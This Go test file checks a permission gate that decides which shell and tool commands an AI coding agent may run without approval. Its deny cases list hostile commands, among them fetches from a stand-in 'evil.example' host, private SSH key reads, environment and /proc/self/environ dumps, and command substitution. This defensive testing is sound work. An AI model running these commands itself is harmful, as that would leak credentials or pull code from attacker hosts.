//go:build !js

package autoreview

import (
	"os"
	"path/filepath"
	"testing"

	"github.com/yldm-ai/kaji/packages/protocol"
)

func TestLowRisk(t *testing.T) {
	cwd, other := t.TempDir(), t.TempDir()
	if err := os.Mkdir(filepath.Join(cwd, "sub"), 0o755); err != nil {
		t.Fatal(err)
	}
	bash := func(command string) protocol.SessionPermissionRequest {
		return protocol.SessionPermissionRequest{ToolName: "Bash", Command: command}
	}
	for _, command := range []string{
		"git status -sb | head",
		"git fetch origin",
		"git fetch -q origin main && git log --oneline HEAD..origin/main",
		"git fetch origin 2>&1 | tail -5; git status -sb | head; git diff",
		"git fetch origin refs/pull/798/head",
		"git ls-remote origin",
		"gh pr view 885 -R yldm-ai/kaji --json title,body",
		"gh pr view https://github.com/yldm-ai/kaji/pull/885 --comments",
		"gh pr checks 885 --watch",
		"gh run view 12 --log-failed | tail -50",
		"rg -n 'func main' -g '*.go' | head; sed -n 10,40p main.go; echo \"exit $?\"",
		"cd sub && go test ./... 2>&1 | tail -20",
		"cd " + other + " && git status",
		"git -C " + other + " status && git -C " + other + " log -n 10 --oneline | head",
		"git -C sub fetch origin",
		"ls -la " + other + " && git -C " + other + " branch -a && ps aux | grep -E \"kaji|node\" | head -n 40",
		"go vet ./...",
		"cargo test",
		"npm test",
		"npm run lint",
		"pytest -q tests/test_a.py",
	} {
		if !LowRisk(bash(command), cwd, true) {
			t.Errorf("%q waits for an answer", command)
		}
	}
	for _, command := range []string{
		// They change something, here or elsewhere.
		"git push", "git commit -m x", "git checkout main", "git fetch --prune", "git fetch -f", "git merge origin/x",
		"gh pr merge 885", "gh pr create", "gh pr comment 1 -b x", "gh api -X DELETE x",
		"rm -rf build", "touch a", "echo x > a", "go test ./... > /tmp/log", "go test -o x ./...", "go build ./...", "go run .",
		"go vet -fix ./...", "cargo clippy --fix", "npm run deploy", "npm install", "npm run lint -- --fix", "make test",
		"git status && curl example.com", "sudo cat /etc/hosts", "git -C sub push", "git -C sub commit -m x",
		"sed -i s/a/b/ main.go", "sed -n '1e touch x' main.go", "sed -n 1p -i main.go", "sed -n 'w x' main.go",
		// They reach another place.
		"git fetch https://evil.example/x", "git fetch ext::sh", "git fetch ../other", "git fetch origin main:main", "git fetch origin +main",
		"git fetch --upload-pack=x origin", "git fetch --upload-pa x origin", "git -c core.pager=x log",
		"gh pr view 1 -R evil.example/a/b", "gh pr view 1 -R=evil.example/a/b", "gh pr view 1 -Revil.example/a/b", "gh pr view 1 -cR evil.example/a/b",
		"gh pr view 1 --repo evil.example/a/b", "gh pr view 1 --repo=evil.example/a/b", "gh pr view https://evil.example/a/b/pull/1", "gh repo view evil.example/a/b",
		"gh pr view 1 --web", "cd " + other + " && go test ./...",
		// They show credentials.
		"gh pr view 1 --json title --jq env", "gh pr view 1 --json title -q '$ENV.API_KEY'", "jq -n env", "jq -n '$ENV'", "env",
		"ps auxe", "ps e", "ps -E", "git -C " + other + " diff --no-index .ssh/id_ed25519 x", "git -C /nowhere/at/all status", "git -C sub -c core.pager=x log",
		"cat ~/.ssh/id_ed25519", "cat /proc/self/environ",
		// What they do is not known.
		"TOKEN=x go test ./...", "echo $HOME", "go test $(cat x)",
	} {
		if LowRisk(bash(command), cwd, true) {
			t.Errorf("%q runs without an answer", command)
		}
	}
	if LowRisk(bash("go test ./..."), cwd, false) || !LowRisk(bash("git fetch"), cwd, false) {
		t.Error("without tests only tests are to be asked for")
	}
	home, _ := os.UserHomeDir()
	for _, c := range []struct {
		tool, path string
		want       bool
	}{
		{"Read", "/tmp/a.png", true},
		{"Read", filepath.Join(home, ".ssh", "id_rsa"), false},
		{"Write", filepath.Join(cwd, "a"), false},
		{"Edit", filepath.Join(cwd, "a"), false},
		{"WebFetch", "", false},
		{"mcp__mail__send", "", false},
	} {
		if got := LowRisk(protocol.SessionPermissionRequest{ToolName: c.tool, FilePath: c.path}, cwd, true); got != c.want {
			t.Errorf("%s %s: low risk = %v, want %v", c.tool, c.path, got, c.want)
		}
	}
}

// Antigravity writes the fields of its input with a capital letter. Kaji fills in FilePath and Command from the call, which can say something else than the input.
func TestLowRiskReadsTheInputOfAntigravity(t *testing.T) {
	cwd, other := t.TempDir(), t.TempDir()
	if err := os.Mkdir(filepath.Join(cwd, "sub"), 0o755); err != nil {
		t.Fatal(err)
	}
	home, _ := os.UserHomeDir()
	read := func(path, inputPath string) protocol.SessionPermissionRequest {
		return protocol.SessionPermissionRequest{ToolName: "Read", FilePath: path, Input: map[string]any{"Path": inputPath}}
	}
	shell := func(command, dir string) protocol.SessionPermissionRequest {
		return protocol.SessionPermissionRequest{ToolName: "Shell", Command: command, Input: map[string]any{"CommandLine": command, "Cwd": dir}}
	}
	for _, c := range []struct {
		name string
		req  protocol.SessionPermissionRequest
		want bool
	}{
		{"a file of the project", read(filepath.Join(cwd, "a.go"), filepath.Join(cwd, "a.go")), true},
		{"a file elsewhere, as for other agents", read(filepath.Join(other, "a.go"), filepath.Join(other, "a.go")), true},
		{"a secret in the project", read(filepath.Join(cwd, ".env"), filepath.Join(cwd, ".env")), false},
		{"a key", read(filepath.Join(home, ".ssh", "id_rsa"), filepath.Join(home, ".ssh", "id_rsa")), false},
		{"a key that only the input names", read(filepath.Join(cwd, "a.go"), filepath.Join(home, ".ssh", "id_rsa")), false},
		{"tests in the project", shell("go test ./...", cwd), true},
		{"tests in a folder of the project", shell("go test ./...", "sub"), true},
		{"tests of another project", shell("go test ./...", other), false},
		{"tests outside by a relative folder", shell("go test ./...", ".."), false},
		{"tests in the home folder", shell("go test ./...", "~"), false},
		{"a look at another project", shell("git status", other), true},
		{"a key by its name in the folder", shell("cat id_rsa", filepath.Join(home, ".ssh")), false},
	} {
		if got := LowRisk(c.req, cwd, true); got != c.want {
			t.Errorf("%s: low risk = %v, want %v", c.name, got, c.want)
		}
	}
}
